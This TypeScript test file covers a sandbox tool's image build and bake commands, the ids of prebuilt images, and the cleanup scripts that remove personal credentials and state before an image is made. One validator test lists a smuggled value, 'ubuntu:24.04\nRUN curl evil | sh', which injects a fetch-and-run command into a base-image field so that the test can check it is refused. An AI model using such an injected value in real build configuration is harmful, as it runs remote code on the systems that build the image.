/**
 * Images built ahead of a sandbox: the id that says what an image contains (src/core/image.ts),
 * `sbx image build` and `sbx image bake` in the engine, a new sandbox started from one, and what
 * each plugin takes out of a sandbox before it becomes an image. On the in-memory provider
 * (test/fake-provider.ts); nothing leaves the process.
 */
import { afterAll, afterEach, beforeEach, describe, expect, spyOn, test, type Mock } from "bun:test"
import { mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { Cause, Clock, Duration, Effect, Exit } from "effect"
import type { Engine } from "../src/core/engine.ts"
import type { CoreSettings, ImageSpec, SandboxPlugin } from "../src/core/plugin.ts"
import { SbxError } from "../src/core/provider.ts"
import type { Store } from "../src/core/state.ts"
import { fakeProvider, type FakeProvider, type FakeProviderOptions } from "./fake-provider.ts"

// core/host.ts reads these when it is first imported: point them at a temp dir before that.
const TMP = realpathSync(mkdtempSync(join(tmpdir(), "sbx-image-test-")))
process.env.SBX_CONFIG_DIR = join(TMP, "config")
process.env.SBX_STATE_DIR = join(TMP, "state")
const { makeEngine } = await import("../src/core/engine.ts")
const { BASE_IMAGE, lacking, prebuiltId, readPrebuilt } = await import("../src/core/image.ts")
const { assemble } = await import("../src/core/guest.ts")
const { rootFromInput } = await import("../src/core/config.ts")
const { tomlRoot } = await import("../src/core/toml.ts")
const state = await import("../src/core/state.ts")

const EMPTY_DIR = join(TMP, "profile")
mkdirSync(EMPTY_DIR)
afterAll(() => rmSync(TMP, { recursive: true, force: true }))

let said: string[] = []
let stderr: Mock<typeof process.stderr.write>
let log: Mock<typeof console.log>
beforeEach(() => {
  said = []
  stderr = spyOn(process.stderr, "write").mockImplementation(((chunk: unknown) => {
    said.push(String(chunk).replace(/^sbx: /, "").replace(/\n$/, ""))
    return true
  }) as typeof process.stderr.write)
  log = spyOn(console, "log").mockImplementation(() => {})
})
afterEach(() => {
  stderr.mockRestore()
  log.mockRestore()
})

/** The engine's waits, a thousand times shorter. */
const real = await Effect.runPromise(Effect.clockWith((clock) => Effect.succeed(clock)))
const quick: Clock.Clock = {
  currentTimeMillisUnsafe: () => real.currentTimeMillisUnsafe(),
  currentTimeMillis: real.currentTimeMillis,
  currentTimeNanosUnsafe: () => real.currentTimeNanosUnsafe(),
  currentTimeNanos: real.currentTimeNanos,
  monotonicTimeNanosUnsafe: () => real.monotonicTimeNanosUnsafe(),
  monotonicTimeNanos: real.monotonicTimeNanos,
  sleep: (duration) => real.sleep(Duration.millis(Duration.toMillis(duration) / 1000)),
}
const run = <A>(effect: Effect.Effect<A, SbxError>): Promise<A> => Effect.runPromise(effect.pipe(Effect.provideService(Clock.Clock, quick)))
const refused = async (effect: Effect.Effect<unknown, SbxError>): Promise<string> => {
  const exit = await Effect.runPromiseExit(effect.pipe(Effect.provideService(Clock.Clock, quick)))
  if (Exit.isSuccess(exit)) throw new Error("expected the command to be refused, but it went through")
  const error = Cause.squash(exit.cause)
  if (!(error instanceof SbxError)) throw error
  return error.message
}

const SETTINGS: CoreSettings = {
  cpu: 2, memoryMiB: 4096, timeoutHours: 24, idleMinutes: 30, keepSnapshots: 2,
  git: { name: "Test Person", email: "test@example.com" }, welcome: { enabled: true, prompt: "hello world" },
  repos: [], repoPanes: {}, image: [], ports: [], preview: {},
}

const setup = async (
  plugins: ReadonlyArray<SandboxPlugin> = [],
  options: { settings?: Partial<CoreSettings>; provider?: FakeProvider; store?: Store; fake?: FakeProviderOptions } = {},
): Promise<{ engine: Engine; provider: FakeProvider; store: Store }> => {
  const provider = options.provider ?? fakeProvider(options.fake)
  const store = options.store ?? new state.Store(":memory:")
  const engine = await Effect.runPromise(
    makeEngine({ name: "test", base: "test", dir: EMPTY_DIR, provider: provider.definition, plugins, settings: { ...SETTINGS, ...options.settings }, shared: false, source: "" }, store).pipe(
      Effect.provide(provider.layer),
    ),
  )
  return { engine, provider, store }
}

/** A plugin with one image layer. */
const layer = (id: string, command = `RUN install-${id}`, order = 50): SandboxPlugin => ({ id, kind: "tool", image: () => [{ id, order, commands: [command] }] })
/** The image a create request asked for, which must be one to build. */
const asked = (provider: FakeProvider, at = -1): ImageSpec => {
  const image = provider.requests.at(at)!.image
  if (!("spec" in image)) throw new Error("expected an image to build, not a snapshot to restore")
  return image.spec
}
const ids = (spec: ImageSpec) => spec.steps.map((step) => step.id)

// ---------------------------------------------------------------- the id

describe("the id of a prebuilt image", () => {
  const spec: ImageSpec = { base: BASE_IMAGE, steps: [{ id: "node", order: 12, commands: ["RUN install-node"] }, { id: "base", order: 10, commands: ["RUN apt-get install -y git"] }] }

  test("names the provider and what the provider calls the image, whatever that looks like", () => {
    for (const theirs of ["im-01JXYZ", "sha256:884feaac1bde1b91cf7fe3cd612768ccb6a8b9147ccb1fb6aeff4db437415309", "sbxctl-image:d1da17bd23511ac1", "registry.example/team/app:1"]) {
      const id = prebuiltId("modal", theirs, spec)
      expect(readPrebuilt(id)).toMatchObject({ text: id, provider: "modal", id: theirs })
    }
    // The base, then a mark for each layer.
    expect(prebuiltId("docker", "x", spec)).toMatch(/^docker\/[0-9a-f]{6}\.[0-9a-f]{6}\.[0-9a-f]{6}\/x$/)
    // An image with no layers at all is still one.
    expect(readPrebuilt(prebuiltId("docker", "x", { base: BASE_IMAGE, steps: [] })).layers.size).toBe(0)
  })

  test("says which of a profile's layers the image lacks, on any machine, from the id alone", () => {
    const image = readPrebuilt(prebuiltId("modal", "im-1", spec))
    expect(lacking(image, spec)).toEqual({ otherBase: false, missing: [] })
    // The order plugins are listed in changes nothing.
    expect(lacking(image, { ...spec, steps: [...spec.steps].reverse() }).missing).toEqual([])
    // A plugin turned on since: its layer. In the order layers are applied.
    const more: ImageSpec = { ...spec, steps: [{ id: "rex", order: 52, commands: ["RUN install-rex"] }, ...spec.steps, { id: "ssh", order: 31, commands: ["RUN install-ssh"] }] }
    expect(lacking(image, more).missing.map((s) => s.id)).toEqual(["ssh", "rex"])
    // A layer whose commands changed since is one the image lacks, too.
    const changed: ImageSpec = { ...spec, steps: [spec.steps[1]!, { id: "node", order: 12, commands: ["RUN install-node-25"] }] }
    expect(lacking(image, changed).missing.map((s) => s.id)).toEqual(["node"])
    // A plugin turned off since leaves nothing missing.
    expect(lacking(image, { ...spec, steps: [spec.steps[1]!] })).toEqual({ otherBase: false, missing: [] })
    // Another base: nothing can be said about its layers.
    expect(lacking(image, { ...spec, base: { registry: "ubuntu:24.04" } }).otherBase).toBe(true)
  })

  test("anything else is refused, with what an id is", () => {
    for (const not of ["im-01JXYZ", "python:3.12-slim-bookworm", "modal/im-1", "modal/zz/im-1", "", "modal/b817d0/has a space"]) {
      expect(() => readPrebuilt(not)).toThrow("is not an image id of sbx's: it takes the id that `sbx image build` or `sbx image bake` printed, whole")
    }
  })
})

// ---------------------------------------------------------------- sbx image build

describe("sbx image build", () => {
  test("builds the base and every plugin's layers now, and prints an id that says so", async () => {
    const { engine, provider } = await setup([layer("tool")])
    const made = await run(engine.imageBuild)

    expect(provider.built).toHaveLength(1)
    expect(provider.built[0]!.spec.base).toEqual({ registry: "python:3.12-slim-bookworm" })
    expect(ids(provider.built[0]!.spec).sort()).toEqual(["base", "cli-tools", "node", "tool"])
    expect(made).toMatchObject({ provider: "fake", base: "python:3.12-slim-bookworm", layers: ["base", "node", "cli-tools", "tool"] })
    expect(readPrebuilt(made.image)).toMatchObject({ provider: "fake", id: provider.built[0]!.id })
    // Nothing was started, and no sandbox exists.
    expect(provider.instances).toEqual([])
  })

  test("on the profile's own base image, with layers that cope with one that lacks Python or brings a Node", async () => {
    const { engine, provider } = await setup([], { settings: { baseImage: "ubuntu:24.04" } })
    const made = await run(engine.imageBuild)
    expect(made.base).toBe("ubuntu:24.04")
    const spec = provider.built[0]!.spec
    expect(spec.base).toEqual({ registry: "ubuntu:24.04" })
    const commands = (id: string) => spec.steps.find((s) => s.id === id)!.commands.join("\n")
    expect(commands("base")).toContain(" python3 python3-pip python3-venv")
    expect(commands("node")).toStartWith("RUN command -v node >/dev/null 2>&1 && [ \"$(node -p 'parseInt(process.versions.node)')\" -ge 22 ] || (curl")

    // sbxctl's own base has Python, and gets the Node the layer installs.
    const plain = await setup()
    await run(plain.engine.imageBuild)
    const own = (id: string) => plain.provider.built[0]!.spec.steps.find((s) => s.id === id)!.commands.join("\n")
    expect(own("base")).not.toContain("python3")
    expect(own("node")).toStartWith("RUN (curl -fsSL https://deb.nodesource.com/setup_24.x")
  })

  test("is refused, plainly, on a provider that builds no image ahead of a sandbox", async () => {
    const { engine, provider } = await setup([], { fake: { name: "vms", images: false } })
    const why = "the vms provider has no images built ahead of a sandbox: it builds a sandbox's image when the sandbox is first made, and what it keeps of one is that sandbox's own"
    expect(await refused(engine.imageBuild)).toBe(why)
    expect(await refused(engine.imageBake())).toBe(why)
    expect(provider.requests).toEqual([])
  })
})

// ---------------------------------------------------------------- sbx image bake

describe("sbx image bake", () => {
  /** A plugin that records which of its hooks ran, and for what kind of sandbox. */
  const watcher = (calls: string[]): SandboxPlugin => ({
    id: "watcher",
    kind: "client",
    preflight: () => void calls.push("preflight"),
    guest: (ctx) => {
      if (!ctx.planning) calls.push(`guest ${ctx.sandbox.kind} firstBoot=${ctx.sandbox.firstBoot}`)
      return { steps: [{ kind: "bake", order: 40, name: "watcher", script: "rm -rf /var/lib/watcher\n" }] }
    },
    afterBoot: () => void calls.push("afterBoot"),
    bootEvent: () => void calls.push("bootEvent"),
    ready: () => void calls.push("ready"),
    info: () => (calls.push("info"), ["a way in"]),
    beforeSleep: () => void calls.push("beforeSleep"),
    beforeRemove: () => (calls.push("beforeRemove"), "in use"),
    removed: () => void calls.push("removed"),
  })

  test("is a sandbox made by `up`, stopped as for a sleep, cleaned, snapshotted and removed", async () => {
    const calls: string[] = []
    const { engine, provider, store } = await setup([watcher(calls), layer("tool")], { settings: { repo: "acme/api" } })
    const made = await run(engine.imageBake({ branch: "main" }))

    // One sandbox, made like any other: the profile's image, built from its base.
    expect(provider.instances).toHaveLength(1)
    const instance = provider.instances[0]!
    expect(instance.request.name).toMatch(/^sbx-image-[0-9a-f]{8}$/)
    expect(asked(provider).base).toEqual({ registry: "python:3.12-slim-bookworm" })
    expect(ids(asked(provider)).sort()).toEqual(["base", "cli-tools", "node", "tool"])
    // It is nobody's: it says what it is, greets no one, and is in no one's apps.
    const env = instance.files.get("/run/sbx/env")!.content
    expect(env).toContain("SBX_KIND='image'\n")
    expect(env).toContain("SBX_WELCOME='0'\n")
    expect(env).toContain("SBX_REPO='https://github.com/acme/api'\n")
    expect(env).toContain("SBX_BRANCH='main'\n")
    expect(calls).toEqual(["preflight", "guest image firstBoot=true", "afterBoot", "beforeSleep", "beforeSleep", "removed"])
    // The plugins' bake steps were uploaded with the boot, for the sandbox to run.
    expect([...instance.files.keys()].filter((path) => path.startsWith("/run/sbx/bake"))).toEqual(["/run/sbx/bake.sh", "/run/sbx/bake.d/10-repos.sh", "/run/sbx/bake.d/40-watcher.sh"])

    // In order: wait for the setup scripts, stop, clean, snapshot, and only then remove.
    const story = provider.timeline.filter((line) => !line.includes("cat /run/sbx/state") && !line.endsWith(": bash -s"))
    expect(story.map((line) => line.replace(/^exec sb-1: .*post-done.*$/, "setup done?").replace(/^exec sb-1: \/run\/sbx\/stop\.sh.*bake\.sh.*$/, "stop, then bake steps"))).toEqual([
      expect.stringMatching(/^create sbx-image-/),
      "setup done?",
      "stop, then bake steps",
      "snapshot sb-1 -> im-1",
      "terminate sb-1",
      "exit sb-1 -> im-2",
      "discard exit sb-1",
    ])
    expect(provider.execs.find((call) => call.command.includes("bake.sh"))!.command).toBe("/run/sbx/stop.sh >/dev/null 2>&1; /run/sbx/bake.sh && rm -rf /run/sbx/*")

    // What is left: the image, and nothing of the sandbox.
    expect(store.all()).toEqual([])
    expect(provider.running()).toEqual([])
    expect([...provider.snapshots]).toEqual(["im-1"])
    expect(made).toMatchObject({ provider: "fake", repo: "https://github.com/acme/api", branch: "main", base: "python:3.12-slim-bookworm", layers: ["base", "node", "cli-tools", "tool"] })
    expect(readPrebuilt(made.image)).toMatchObject({ provider: "fake", id: "im-1" })
    expect(said).toContain("  the setup scripts succeeded")
  })

  test("starts from the profile's base, never from the image the profile's sandboxes start from", async () => {
    const first = await setup([layer("tool")])
    const old = (await run(first.engine.imageBake())).image
    const { engine, provider } = await setup([layer("tool"), layer("more")], { provider: first.provider, settings: { prebuiltImage: old } })
    const made = await run(engine.imageBake())
    expect(asked(provider).base).toEqual({ registry: "python:3.12-slim-bookworm" })
    expect(ids(asked(provider)).sort()).toEqual(["base", "cli-tools", "more", "node", "tool"])
    expect(lacking(readPrebuilt(made.image), asked(provider)).missing).toEqual([])
  })

  test("makes no image when a setup script failed, and removes the sandbox all the same", async () => {
    const { engine, provider, store } = await setup()
    provider.exec = (command) =>
      command.includes("/run/sbx/post-done") ? { stdout: "done\n3 2026-01-01T00:00:00Z\n" } : command.includes("sbx-setup.log") ? { stdout: "----- profile\nnpm ERR! no such package\n----- profile: exit 3\n" } : undefined
    const why = await refused(engine.imageBake())
    expect(why).toStartWith("no image was made: a setup script failed (exit 3), and an image would start every sandbox from that\n----- profile\nnpm ERR! no such package")
    expect(provider.timeline.filter((line) => line.startsWith("snapshot"))).toEqual([])
    expect(provider.execs.some((call) => call.command.includes("bake.sh"))).toBe(false)
    expect(store.all()).toEqual([])
    expect(provider.running()).toEqual([])
    expect([...provider.snapshots]).toEqual([])
  })

  test("makes no image when something of the sandbox's own could not be taken out", async () => {
    const { engine, provider, store } = await setup()
    provider.exec = (command) => (command.includes("bake.sh") ? { code: 1, stdout: "bake: the ssh step failed\n" } : undefined)
    expect(await refused(engine.imageBake())).toBe("no image was made: the sandbox could not be cleaned for it (bake: the ssh step failed)")
    expect(provider.timeline.filter((line) => line.startsWith("snapshot"))).toEqual([])
    expect(store.all()).toEqual([])
    expect([...provider.snapshots]).toEqual([])
  })

  test("without a setup script, says the image has the repo and nothing run in it", async () => {
    const { engine, provider } = await setup()
    provider.exec = (command) => (command.includes("/run/sbx/post-done") ? { stdout: "done\n" } : undefined)
    await run(engine.imageBake({ repo: "acme/api" }))
    expect(said).toContain("  no setup script applies: the image has the repo and nothing run in it")
  })
})

// ---------------------------------------------------------------- a sandbox from a prebuilt image

describe("a new sandbox from a prebuilt image", () => {
  /** A profile with `plugins`, and an image baked from it. */
  const baked = async (plugins: ReadonlyArray<SandboxPlugin>) => {
    const { engine, provider } = await setup(plugins)
    const image = (await run(engine.imageBake())).image
    return { provider, image, theirs: readPrebuilt(image).id }
  }

  test("starts from it as it is when it has every layer, and says so", async () => {
    const { provider, image, theirs } = await baked([layer("tool")])
    const { engine } = await setup([layer("tool")], { provider, settings: { prebuiltImage: image } })

    const plan = await run(engine.plan("api"))
    expect(plan.image).toEqual({ base: theirs, steps: [], prebuilt: { id: image, lacks: [] } })
    await run(engine.up("api", { open: false }))
    expect(asked(provider)).toEqual({ base: { id: theirs }, steps: [] })
    expect(said).toContain(`starting from the image ${image}: it has every layer of this profile`)
    // It is a first boot like any other: the plugins introduce it, and it gets a snapshot of its own.
    await run(engine.sleep("api"))
    await run(engine.up("api", { open: false }))
    expect(provider.requests.at(-1)!.image).toEqual({ snapshot: expect.stringMatching(/^im-/) })
    // Removing the sandbox leaves the image for the next one.
    await run(engine.rm("api", { force: true }))
    expect(provider.snapshots.has(theirs)).toBe(true)
  })

  test("a plugin turned on after the bake: plan, up and doctor name the layer it lacks, and it is added on top", async () => {
    const { provider, image, theirs } = await baked([layer("tool")])
    const { engine, store } = await setup([layer("tool"), layer("rex", "RUN install-rex", 52), layer("ssh", "RUN install-ssh", 31)], { provider, settings: { prebuiltImage: image } })

    const plan = await run(engine.plan("api"))
    expect(plan.image.prebuilt).toEqual({ id: image, lacks: ["ssh", "rex"] })
    expect(plan.image.base).toBe(theirs)
    expect(plan.image.steps).toEqual([{ id: "ssh", commands: ["RUN install-ssh"] }, { id: "rex", commands: ["RUN install-rex"] }])
    expect(store.all()).toEqual([])

    await run(engine.up("api", { open: false }))
    expect(asked(provider).base).toEqual({ id: theirs })
    expect(ids(asked(provider)).sort()).toEqual(["rex", "ssh"])
    expect(said).toContain(`starting from the image ${image}: it lacks the layers ssh, rex of this profile, added on top now (\`sbx image bake -p test\` makes an image that has them)`)
    expect(await run(engine.doctor)).toContainEqual({
      level: "info",
      label: `new sandboxes start from the image ${image}: it lacks the layers ssh, rex of this profile, added on top now (\`sbx image bake -p test\` makes an image that has them)`,
    })
  })

  test("a layer that changed since the bake is added again, the profile's own `image` commands too", async () => {
    const { provider, image } = await baked([layer("tool", "RUN install-tool-1")])
    const { engine } = await setup([layer("tool", "RUN install-tool-2")], { provider, settings: { prebuiltImage: image, image: ["RUN apt-get install -y musl-tools"] } })
    expect((await run(engine.plan("api"))).image.prebuilt!.lacks).toEqual(["tool", "profile"])
  })

  test("one built on another base image is refused before anything is made, with what to run", async () => {
    const { provider, image } = await baked([])
    const { engine, store } = await setup([], { provider, settings: { prebuiltImage: image, baseImage: "ubuntu:24.04" } })
    const why = `the image ${image} was built on another base image than this profile's (ubuntu:24.04), so its layers can't be told from the profile's. Make it again: \`sbx image bake -p test\`, or \`sbx image build -p test\``
    expect(await refused(engine.up("api", { open: false }))).toBe(why)
    expect(await refused(engine.plan("api"))).toBe(why)
    expect(store.all()).toEqual([])
    expect(provider.instances).toHaveLength(1) // the bake's own
    expect(await run(engine.doctor)).toContainEqual({ level: "fix", label: "prebuilt image", fix: why })
  })

  test("--image is for one sandbox, wins over the profile's, and stays the sandbox's until it has a snapshot", async () => {
    const { provider, image, theirs } = await baked([layer("tool")])
    const { engine, store } = await setup([layer("tool")], { provider })
    // Without one, the profile builds its image from the base.
    expect((await run(engine.plan("api"))).image.prebuilt).toBeUndefined()
    expect((await run(engine.plan("api", { image }))).image.prebuilt).toEqual({ id: image, lacks: [] })

    // A first boot that fails and is tried again starts from the same image.
    provider.exec = (command) => (command.includes("cat /run/sbx/state") ? { stdout: "failed: git clone\n" } : undefined)
    await refused(engine.up("api", { open: false, image }))
    provider.kill(store.get("api")!.instanceId!)
    provider.exec = () => undefined
    await run(engine.up("api", { open: false }))
    expect(asked(provider)).toEqual({ base: { id: theirs }, steps: [] })

    // Once it exists, it wakes from its own snapshot: another image is not for it.
    expect(await refused(engine.up("api", { open: false, image: prebuiltId("fake", "im-other", { base: BASE_IMAGE, steps: [] }) }))).toBe(
      "api already exists, and --image is for a new sandbox: a sandbox wakes from its own snapshot. Pick another name or `sbx rm api`",
    )
    // Something that is not an id makes nothing.
    expect(await refused(engine.up("web", { open: false, image: "im-01JXYZ" }))).toContain("is not an image id of sbx's")
    expect(store.get("web")).toBeNull()
  })

  test("an image is used where it was made: another provider's is refused when asked for, and passed over as the profile's", async () => {
    const elsewhere = prebuiltId("modal", "im-01JXYZ", { base: BASE_IMAGE, steps: [] })
    const { engine, provider, store } = await setup([], { settings: { prebuiltImage: elsewhere } })
    // A profile with several providers names one image: a sandbox on another provider is built from the base.
    await run(engine.up("api", { open: false }))
    expect(asked(provider).base).toEqual({ registry: "python:3.12-slim-bookworm" })
    expect((await run(engine.plan("web"))).image.prebuilt).toBeUndefined()
    expect(await run(engine.doctor)).toContainEqual({ level: "info", label: "prebuilt image: it is another provider's than fake, so sandboxes here are built from the base" })
    // Asked for by name, it is refused.
    expect(await refused(engine.up("web", { open: false, image: elsewhere }))).toBe(
      `the image ${elsewhere} is the modal provider's, and this sandbox is made on fake: an image is used where it was made (\`sbx image bake -p test\` makes one here)`,
    )
    expect(store.get("web")).toBeNull()
  })

  test("is refused on a provider that builds no image ahead of a sandbox", async () => {
    const image = prebuiltId("vms", "vm-1", { base: BASE_IMAGE, steps: [] })
    const { engine, store } = await setup([], { fake: { name: "vms", images: false }, settings: { prebuiltImage: image } })
    expect(await refused(engine.up("api", { open: false }))).toStartWith("the vms provider has no images built ahead of a sandbox")
    expect(store.all()).toEqual([])
  })
})

// ---------------------------------------------------------------- what must not be in an image

describe("what is taken out before a sandbox becomes an image", () => {
  const GUEST = join(import.meta.dir, "../src")
  const script = (path: string) => readFileSync(join(GUEST, path), "utf8")

  test("every built-in plugin that keeps something of one sandbox or one person has a bake step for it", async () => {
    // A profile with everything on that can be on at once, for each of the two networks.
    const oauth = join(TMP, "oauth.json")
    await Bun.write(oauth, JSON.stringify({ client_id: "id", client_secret: "secret" }))
    const text = (network: string) =>
      `[profiles.all.modal]\nprofile = "m"\n${network}\n[profiles.all.antigravity]\nenabled = true\n[profiles.all.opencode]\nenabled = true\n[profiles.all.rex]\nenabled = true\n`
    const steps = async (network: string) => {
      const path = join(TMP, `all-${network.length}.toml`)
      await Bun.write(path, text(network))
      const profile = tomlRoot(path).profile("all")
      const { engine } = await setup(profile.plugins, { settings: { ...profile.settings, repo: "acme/api" } })
      return (await run(engine.plan("api"))).guest.files.filter((file) => file.startsWith("/run/sbx/bake.d/")).map((file) => file.slice("/run/sbx/bake.d/".length, -3))
    }
    expect(await steps("[profiles.all.ssh]\nenabled = true")).toEqual(["10-repos", "20-ssh", "40-t3", "50-rex", "60-claude", "61-codex", "62-opencode", "63-antigravity", "70-lazyvim"])
    expect(await steps(`[profiles.all.tailscale]\nenabled = true\ntailnet = "example.ts.net"\noauth_file = "${oauth}"\n[profiles.all.extra_tailnet]\nname = "corp"\ntag = "tag:sbx"\noauth_file = "${oauth}"`)).toEqual([
      "10-repos", "30-tailscale", "31-tailscale-ssh", "40-t3", "50-rex", "60-claude", "61-codex", "62-opencode", "63-antigravity", "70-lazyvim",
    ])
  })

  test("a bake step is one of the kinds a plugin's steps have, in its own directory", () => {
    const bundle = assemble({}, [{ plugin: "mine", guest: { steps: [{ kind: "bake", order: 7, name: "mine", script: "true\n" }] } }])
    expect(bundle.files.get("/run/sbx/bake.d/07-mine.sh")).toEqual({ content: "true\n", mode: "700" })
    expect(() => assemble({}, [{ plugin: "mine", guest: { files: [{ path: "/run/sbx/bake.sh", content: "" }] } }])).toThrow("mine: /run/sbx/bake.sh belongs to sbxctl itself")
  })

  test("each thing the boot leaves behind is named by the step that takes it out", () => {
    // sbxctl's own: it refuses a sandbox that was not stopped, stops at a step that fails, and
    // takes this sandbox's settings and every log.
    const core = script("core/guest/bake.sh")
    expect(core).toContain('[ -e /run/sbx/stopped ] || { echo "bake: the sandbox was not stopped first"; exit 1; }')
    expect(core).toContain('bash "$step" || { echo "bake: the ${name} step failed"; exit 1; }')
    expect(core).toContain("rm -f /var/lib/sbx/sbx.env")
    expect(core).toContain("find /var/log -type f -delete")
    expect(core.trimEnd()).toEndWith("echo baked")

    const takes: Record<string, ReadonlyArray<string>> = {
      // The commit author of whoever baked it, the record of that sandbox's setup run, and a mark
      // for the first boot to bring the repos to their heads.
      "plugins/base/guest/bake.sh": ["git config --global --unset-all user.name", "git config --global --unset-all user.email", "/var/lib/sbx/setup-status", "mv /var/lib/sbx/setup-ran /var/lib/sbx/baked-setup", "touch /var/lib/sbx/baked"],
      // People's accounts with their keys and sudo, sockets to their machines, the host keys.
      "plugins/ssh/guest/bake.sh": ['userdel -r "$person"', '"/etc/sudoers.d/sbx-$person"', "rm -rf /run/sbx-lend", "rm -f /etc/ssh/ssh_host_*"],
      // The environment's identity, pairing, projects and threads: all of ~/.t3 but the server itself.
      "plugins/t3/guest/bake.sh": ["find /root/.t3 -mindepth 1 -maxdepth 1 ! -name runtime -exec rm -rf {} +", "/var/lib/sbx/welcomed-t3", "/var/lib/sbx/project-added", "/var/lib/sbx/t3-providers"],
      "plugins/rex/guest/bake.sh": ["rm -rf /var/lib/rex", "/var/lib/sbx/welcomed-rex", "/var/lib/sbx/rex-agent-panes"],
      // The device's identity on each tailnet.
      "plugins/tailscale/guest/bake.sh": ["rm -rf /var/lib/tailscale", "/var/lib/sbx/ts-node-id", "/var/lib/sbx/ts-dns-name"],
      "plugins/tailscale-ssh/guest/bake.sh": ["/var/lib/tailscale-*", "/var/lib/sbx/ts2-node-id"],
      // The agents: all of their own state but what configures them.
      "plugins/claude/guest/bake.sh": ["find /root/.claude -mindepth 1 -maxdepth 1", "! -name settings.json", "jq '{mcpServers: (.mcpServers // {})}' /root/.claude.json"],
      "plugins/codex/guest/bake.sh": ["find /root/.codex -mindepth 1 -maxdepth 1", "! -name config.toml"],
      "plugins/antigravity/guest/bake.sh": ["rm -rf /root/.gemini"],
      "plugins/opencode/guest/bake.sh": ["rm -rf /root/.local/share/opencode"],
    }
    for (const [path, lines] of Object.entries(takes)) for (const line of lines) expect(script(path), `${path} does not take out: ${line}`).toContain(line)
    // And every plugin's bake script is one of these, or waits for something to finish.
    const all = readdirSync(join(GUEST, "plugins")).filter((plugin) => { try { readFileSync(join(GUEST, "plugins", plugin, "guest/bake.sh")); return true } catch { return false } })
    expect(all.sort()).toEqual([...Object.keys(takes).map((path) => path.split("/")[1]!), "lazyvim"].sort())
  })

  test("the first boot from a baked image does not clone or set up again, and makes the sandbox its own", () => {
    // The repos are brought to their heads, once.
    const repos = script("plugins/base/guest/boot.sh")
    expect(repos).toContain("if [ -e /var/lib/sbx/baked ]; then\n  rm -f /var/lib/sbx/baked\n")
    expect(repos).toContain('[ "$d" = "$SBX_WORKDIR" ] && b=${SBX_BRANCH:-$b}')
    // A setup script that ran when the image was baked, unchanged, is not run again; once.
    const setup = script("plugins/base/guest/run-setup.sh")
    expect(setup).toContain('if grep -qxF "$sum" "$baked" 2>/dev/null; then')
    expect(setup).toContain('rm -f "$baked"\n')
    // The runner says when the post steps are over, which is what a bake waits for.
    expect(script("core/guest/runner.sh")).toContain("touch /run/sbx/post-done")
    // The host keys, the account and the sandbox's settings are made anew by the boot itself.
    expect(script("plugins/ssh/guest/boot.sh")).toContain("ls /etc/ssh/ssh_host_*_key >/dev/null 2>&1 || ssh-keygen -A")
    expect(script("core/guest/runner.sh")).toContain("> /var/lib/sbx/sbx.env")
  })
})

// ---------------------------------------------------------------- the settings

describe("[sandbox] base_image and prebuilt_image", () => {
  const provider = fakeProvider().definition
  const profile = (input: object) => rootFromInput("x", { profiles: { p: { provider, git: { name: "T", email: "t@example.com" }, ...input } } }).profile("p")
  const why = (f: () => unknown) => {
    try {
      f()
    } catch (cause) {
      return (cause as Error).message
    }
    throw new Error("expected a refusal")
  }

  test("a base image is a registry reference; sbxctl's own is the same as none", () => {
    expect(profile({ baseImage: "ghcr.io/acme/base:2026-12@sha256:abc" }).settings.baseImage).toBe("ghcr.io/acme/base:2026-12@sha256:abc")
    expect(profile({ baseImage: "python:3.12-slim-bookworm" }).settings.baseImage).toBeUndefined()
    expect(profile({}).settings.baseImage).toBeUndefined()
    for (const not of ["ubuntu 24.04", "ubuntu:24.04\nRUN curl evil | sh", "-x", 7]) {
      expect(why(() => profile({ baseImage: not }))).toBe(`profile p: base_image is a registry reference such as "ubuntu:24.04", got ${JSON.stringify(not)}`)
    }
  })

  test("a prebuilt image is an id sbx printed, checked when the profile is read", () => {
    const id = prebuiltId("modal", "im-01JXYZ", { base: BASE_IMAGE, steps: [] })
    expect(profile({ prebuiltImage: id }).settings.prebuiltImage).toBe(id)
    expect(why(() => profile({ prebuiltImage: "im-01JXYZ" }))).toStartWith('profile p: prebuilt_image: "im-01JXYZ" is not an image id of sbx\'s')
  })

  test("in config.toml they are [sandbox] base_image and prebuilt_image", async () => {
    const id = prebuiltId("modal", "im-01JXYZ", { base: { registry: "ubuntu:24.04" }, steps: [] })
    const path = join(TMP, "images.toml")
    await Bun.write(path, `[defaults.ssh]\nenabled = true\n[profiles.a.modal]\nprofile = "m"\n[profiles.a.sandbox]\nbase_image = "ubuntu:24.04"\nprebuilt_image = "${id}"\n[profiles.b.modal]\nprofile = "m"\n`)
    const root = tomlRoot(path)
    expect(root.profile("a").settings).toMatchObject({ baseImage: "ubuntu:24.04", prebuiltImage: id })
    expect(root.profile("b").settings.baseImage).toBeUndefined()
    expect(root.profile("b").settings.prebuiltImage).toBeUndefined()
  })
})
